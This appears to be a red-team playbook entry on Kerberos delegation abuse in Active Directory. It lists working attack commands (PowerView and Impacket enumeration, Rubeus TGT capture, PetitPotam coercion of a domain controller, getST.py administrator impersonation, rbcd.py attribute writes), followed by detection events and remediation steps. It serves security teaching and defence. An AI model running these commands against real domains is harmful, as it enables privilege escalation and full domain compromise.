---
id: AD-DELEGATION-ABUSE
title: "Kerberos Delegation Abuse (Unconstrained / Constrained / RBCD)"
category: active-directory
attack: ["T1558", "T1550.003", "T1187"]
platforms: ["windows", "linux", "ad"]
tags: ["kerberos", "delegation", "s4u", "coercion"]
tools: ["rubeus", "impacket", "mimikatz", "petitpotam"]
risk: high
---
# Kerberos Delegation Abuse (Unconstrained / Constrained / RBCD)

> **ATT&CK:** T1558, T1550.003, T1187 · **Category:** Active Directory · **Platforms:** windows, linux, ad · **OPSEC risk:** high

## Overview

Kerberos delegation lets a service act on behalf of users. Unconstrained delegation hosts cache the TGTs of every user that authenticates to them, so compromising such a host (and coercing a DC to authenticate to it) yields a DC's TGT and full domain compromise. Constrained delegation (and Resource-Based Constrained Delegation) lets an account use S4U2Self/S4U2Proxy to obtain service tickets impersonating arbitrary users (e.g. Domain Admin) to specific services. These are high-impact privilege-escalation and lateral-movement paths found constantly in real environments.

## Commands

```bash
# PowerView: find unconstrained hosts and constrained-delegation accounts.
Get-DomainComputer -Unconstrained | select name  ; Get-DomainComputer -TrustedToAuth | select name,msds-allowedtodelegateto
# Impacket: enumerate all delegation relationships from Linux.
findDelegation.py <DOMAIN>/<USER>:'<PASSWORD>' -dc-ip <DC_IP>
# On a compromised unconstrained host, capture incoming TGTs as they arrive.
Rubeus.exe monitor /interval:5 /nowrap
# Coerce the DC to authenticate to the unconstrained host so its TGT is captured (also: Coercer, printerbug).
python3 PetitPotam.py <ATTACKER_HOST_FQDN> <DC_IP>
# Constrained delegation: S4U to mint a CIFS ticket as administrator to the target.
getST.py -spn cifs/<TARGET_FQDN> -impersonate administrator <DOMAIN>/<SVC_ACCOUNT>:'<PASSWORD>' -dc-ip <DC_IP>
# RBCD: write msDS-AllowedToActOnBehalfOfOtherIdentity, then S4U with getST.py -impersonate administrator.
rbcd.py -delegate-from '<ATTACKER_COMPUTER>$' -delegate-to '<TARGET_COMPUTER>$' -action write <DOMAIN>/<USER>:'<PASSWORD>' -dc-ip <DC_IP>
```

## Detection & OPSEC

Coercion (PetitPotam/EFSRPC, PrinterBug/MS-RPRN, DFSCoerce) generates inbound RPC to the DC and an outbound authentication from the DC to the attacker host — an anomalous DC-initiated SMB/Kerberos auth to a workstation. S4U2Self/S4U2Proxy abuse shows DC events 4769 with Transited Services populated and tickets issued for a sensitive user to a service the requester controls. RBCD writes change computer object attribute msDS-AllowedToActOnBehalfOfOtherIdentity (event 4742 'computer account changed' / 5136 directory object modified). Ticket forging/reuse appears as pass-the-ticket (4624 logons with unusual ticket characteristics). Defender for Identity flags coercion and delegation abuse.

## Remediation

Eliminate unconstrained delegation wherever possible; where required, place such hosts in Tier 0 and mark all privileged accounts 'Account is sensitive and cannot be delegated' (UF_NOT_DELEGATED) and add them to the Protected Users group so their TGTs are never cached. Patch/limit coercion vectors (disable the Print Spooler on DCs, apply EFSRPC/PetitPotam mitigations, enforce SMB signing and EPA). Review constrained-delegation (msDS-AllowedToDelegateTo) and RBCD (msDS-AllowedToActOnBehalfOfOtherIdentity) configurations and restrict who can write computer object attributes (MachineAccountQuota 0; remove GenericWrite on computers). Alert on 4742/5136 changes to the delegation attributes and on DC-sourced authentication to non-DC hosts.

## References

- https://attack.mitre.org/techniques/T1187/
- https://www.thehacker.recipes/ad/movement/kerberos/delegations
- https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/unconstrained-delegation

